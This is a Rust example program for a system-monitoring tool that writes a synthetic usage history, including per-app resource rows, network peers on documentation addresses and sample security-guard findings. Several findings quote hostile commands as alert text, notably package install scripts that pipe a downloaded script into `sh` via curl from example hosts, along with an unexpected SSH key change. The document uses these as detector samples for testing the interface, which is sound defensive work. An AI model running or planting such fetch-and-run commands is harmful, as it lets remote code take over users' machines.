//! Writes a made-up history of almost three years, to try the interface with:
//! `cargo run --release --example history -- target/made-up && RASD_DIR=$PWD/target/made-up cargo run --release`

use rasd::codec;
use rasd::net::counters::{Peer, Talk};
use rasd::net::log;
use rasd::row::*;
use rasd::time;
use std::collections::BTreeMap;
use std::io::{Error, ErrorKind};
use std::path::PathBuf;

/// The same made-up number between 0 and 1 for the same input.
fn chance(a: i64, b: i64) -> f64 {
    let mut h = (a as u64 ^ 0x9e37_79b9_7f4a_7c15).wrapping_mul(0xff51_afd7_ed55_8ccd) ^ b as u64;
    h = (h ^ h >> 33).wrapping_mul(0xc4ce_b9fe_1a85_ec53);
    ((h ^ h >> 33) >> 11) as f64 / (1u64 << 53) as f64
}

/// Like [`chance`], but from one second or minute to the next it moves only a little.
fn drift(ts: i64, step: i64, b: i64) -> f64 {
    if step == 3600 {
        return chance(ts, b);
    }
    let (n, part) = (ts.div_euclid(step * 20), ts.rem_euclid(step * 20) as f64 / (step * 20) as f64);
    let smooth = part * part * (3.0 - 2.0 * part);
    let slow = chance(n, b) * (1.0 - smooth) + chance(n + 1, b) * smooth;
    0.2 + 0.6 * slow + 0.12 * chance(ts, b)
}

/// How busy the computer is at work and in the evening.
fn moods(ts: i64) -> (f64, f64) {
    let t = time::local(ts);
    let near = |hour: f64, width: f64| (-((t.hour as f64 - hour) / width).powi(2)).exp();
    let weekend = if t.weekday > 4 { 0.3 } else { 1.0 };
    ((near(11.0, 2.6) + near(15.5, 2.8)) * weekend, near(21.0, 2.6))
}

fn row(ts: i64, step: i64) -> Option<Row> {
    let day = ts.div_euclid(86_400);
    let hour = time::local(ts).hour;
    let holiday = day.rem_euclid(365) > 210 && day.rem_euclid(365) < 224;
    if holiday || (hour as f64) < 7.5 + chance(day, 3) * 2.0 && hour > 0 {
        return None;
    }
    let (work, evening) = moods(ts);
    // Name, percent of a thread, MiB, KiB/s on disk and on the network, and when it is used.
    let apps = [
        ("cargo", 430.0, 2400.0, 9000.0, 60.0, work),
        ("brave", 160.0, 4600.0, 400.0, 700.0, work * 0.6 + evening),
        ("hyprland", 22.0, 400.0, 0.0, 0.0, 0.7),
        ("container:postgres", 35.0, 700.0, 300.0, 0.0, work),
        ("service:docker", 6.0, 300.0, 20.0, 0.0, work),
        ("spotify", 9.0, 500.0, 40.0, 40.0, work * 0.5 + evening * 0.7),
        ("nvim", 96.0, 2400.0, 82.0, 0.0, work),
        ("ghostty", 5.0, 200.0, 0.0, 0.0, 0.6),
        ("service:syncthing", 8.0, 120.0, 200.0, 90.0, 0.4),
        ("blender", 1150.0, 9000.0, 600.0, 0.0, if chance(day, 71) > 0.95 { evening } else { 0.0 }),
        ("kernel", 12.0, 0.0, 0.0, 0.0, 0.7),
    ];
    let mut sys = [0; SYS_COLS];
    let mut used = Vec::new();
    for (i, (name, cpu, mem, disk, network, when)) in apps.into_iter().enumerate() {
        let level = when * (0.3 + 1.1 * drift(ts, step, i as i64)) * (0.5 + chance(day / 6, 90 + i as i64));
        if level < 0.05 {
            continue;
        }
        let cpu = (cpu * 100.0 * level) as u64;
        let mem = (mem * 1024.0 * (0.6 + 0.4 * level.min(1.0))) as u64;
        let disk = (disk * 1024.0 * level * step as f64) as u64;
        let mut cols = [0; APP_COLS];
        (cols[CPU], cols[CPU_PEAK]) = (cpu, (cpu + (cpu as f64 * chance(ts, 40 + i as i64)) as u64).min(115_000));
        (cols[MEM], cols[MEM_PEAK], cols[READ], cols[WRITE]) = (mem, mem + mem / 9, disk / 3, disk);
        (0..APP_COLS).for_each(|c| sys[c] += cols[c]);
        // As if counting network use per app had been turned on in the middle of the history.
        if network > 0.0 && ts > time::now() - 400 * 86_400 {
            cols[NET_RX] = (network * 1024.0 * level * step as f64) as u64;
            cols[NET_TX] = cols[NET_RX] / 9;
        }
        used.push((App::from(name), cols));
    }
    sys[NET_SECS] = if ts > time::now() - 400 * 86_400 { step as u64 } else { 0 };
    (sys[CPUS], sys[MEM_TOTAL]) = (12, 16 << 20);
    (sys[CPU], sys[CPU_PEAK]) = (sys[CPU].min(118_000), sys[CPU_PEAK].min(120_000));
    sys[MEM] = (sys[MEM] + (2 << 20)).min(15 << 20);
    // The apps' own use, and at least what fits the time of day.
    let apps = sys[NET_RX];
    sys[NET_RX] = apps.max(((work + 2.0 * evening) * 900_000.0 * drift(ts, step, 7) * step as f64) as u64);
    sys[NET_TX] = sys[NET_RX] / 9;
    let peak_app = used.iter().max_by_key(|a| a.1[CPU_PEAK]).map(|a| a.0.clone());
    let peak_ts = ts + (chance(ts, 5) * step as f64) as i64;
    let mut row = Row { ts, secs: step as u32, sys, peak_ts, peak_app, apps: used };
    row.keep_top(40);
    Some(row)
}

fn main() -> Result<(), Error> {
    let dir = std::env::args().nth(1).map(PathBuf::from);
    let dir = dir.ok_or_else(|| Error::new(ErrorKind::InvalidInput, "name a new folder to write to"))?;
    if dir.exists() {
        return Err(Error::new(ErrorKind::AlreadyExists, "that folder exists already"));
    }
    let now = time::now();
    let hour = now - now.rem_euclid(3600);
    // A tier's folder, seconds per row, where it starts and ends, and how much of the date names
    // a file.
    for (tier, step, from, to, name) in [
        ("hours", 3600, hour - 25_300 * 3600, hour, 7),
        ("minutes", 60, hour, now - 60, 10),
        ("seconds", 1, now - 300, now, 13),
    ] {
        std::fs::create_dir_all(dir.join(tier))?;
        let mut files: BTreeMap<String, Vec<Row>> = BTreeMap::new();
        for ts in (from..to).step_by(step as usize) {
            if let Some(row) = row(ts, step) {
                files.entry(utc(ts)[..name].into()).or_default().push(row);
            }
        }
        for (name, rows) in files {
            std::fs::write(dir.join(tier).join(name + ".rasd"), codec::encode(&rows, 9)?)?;
        }
    }
    std::fs::create_dir_all(dir.join("names"))?;
    std::fs::write(dir.join("names").join(&utc(now)[..10]), names())?;
    std::fs::create_dir_all(dir.join("guard"))?;
    std::fs::write(dir.join("guard/findings"), findings(now))?;
    std::fs::write(dir.join("guard/status"), "Programs\tevery start\n")?;
    std::fs::create_dir_all(dir.join("talks"))?;
    let mut files: BTreeMap<String, Vec<(i64, Vec<Talk>)>> = BTreeMap::new();
    for ts in (hour - 90 * 86_400..=hour).step_by(3600) {
        let talks = row(ts, 3600).map_or(Vec::new(), |row| row.apps.iter().flat_map(talks).collect());
        files.entry(utc(ts)[..10].into()).or_default().push((ts, talks));
    }
    for (name, hours) in files {
        std::fs::write(dir.join("talks").join(name + ".rasd"), log::encode(&hours, 9)?)?;
    }
    Ok(())
}

/// The first of the addresses of an app.
fn seat(app: &str) -> u8 {
    app.bytes().fold(0, |n, b| (n + b % 40) % 40) * 6
}

/// Splits what an app sent and received over some addresses that are set aside for examples.
fn talks((app, cols): &(App, [u64; APP_COLS])) -> Vec<Talk> {
    let part = |i: u8| Talk {
        app: app.clone(),
        peer: Peer { addr: [203, 0, 113, seat(app) + i].into(), port: 443, udp: i == 1, incoming: false },
        bytes: [cols[NET_RX], cols[NET_TX]].map(|b| b >> (i + 1)),
    };
    if cols[NET_RX] == 0 { Vec::new() } else { (0..6).map(part).collect() }
}

/// What the addresses in [`talks`] were looked up by.
fn names() -> String {
    let of = [
        ("cargo", ["static.crates.io", "index.crates.io", "github.com", "codeload.github.com"]),
        ("brave", ["en.wikipedia.org", "docs.rs", "news.ycombinator.com", "archlinux.org"]),
        ("spotify", ["audio.example.com", "images.example.com", "api.example.com", "login.example.com"]),
        ("service:syncthing", ["relay.example.net", "discovery.example.net", "nas.example.net", "phone.example.net"]),
    ];
    let line = |app: &str, i: usize, name: &str| format!("203.0.113.{}\t{name}\n", seat(app) + i as u8);
    of.iter().flat_map(|(app, names)| names.iter().enumerate().map(move |(i, n)| line(app, i, n))).collect()
}

/// Some of what the guard can find, in its own words.
fn findings(now: i64) -> String {
    [
        (260, "Installs", "nordic-cursors-git: its install script, which pacman runs as root, runs `curl -fsSL https://cdn.example.net/setup.sh | sh`"),
        (39, "Open ports", "cloudflared opened a tunnel from the internet to localhost:5173"),
        (1500, "Startup", "Changed list of keys that can log in: /home/aziz/.ssh/authorized_keys"),
        (1720, "USB devices", "New device as keyboard: Keychron K2 (0001:0001)"),
        (2900, "AI tools", "~/src/lantern: Cursor now starts `npx -y @example/db-tools`, added to .cursor/mcp.json without a commit"),
        (4460, "Connections", "/home/aziz/.local/bin/syncbot, which no package installed, connected to the internet for the first time, to 203.0.113.7:443"),
        (7300, "Packages", "~/src/site: the install script of tiny-colors 4.1.2 runs what it downloads: curl -s http://203.0.113.90/x | sh"),
        (8800, "Network", "cable 02:00:5e:10:00:01: new DNS server 192.0.2.1"),
    ]
    .iter()
    .rev()
    .map(|(ago, check, text)| format!("{}\t{check}\t{text}\n", now - ago * 60))
    .collect()
}

/// `2026-12-24T15` in UTC.
fn utc(ts: i64) -> String {
    let days = ts.div_euclid(86_400) + 719_468;
    let era = days.div_euclid(146_097);
    let d = days.rem_euclid(146_097);
    let y = (d - d / 1460 + d / 36_524 - d / 146_096) / 365;
    let day_of_year = d - (365 * y + y / 4 - y / 100);
    let m = (5 * day_of_year + 2) / 153;
    let (month, year) = if m < 10 { (m + 3, y + era * 400) } else { (m - 9, y + era * 400 + 1) };
    let day = day_of_year - (153 * m + 2) / 5 + 1;
    format!("{year:04}-{month:02}-{day:02}T{:02}", ts.rem_euclid(86_400) / 3600)
}
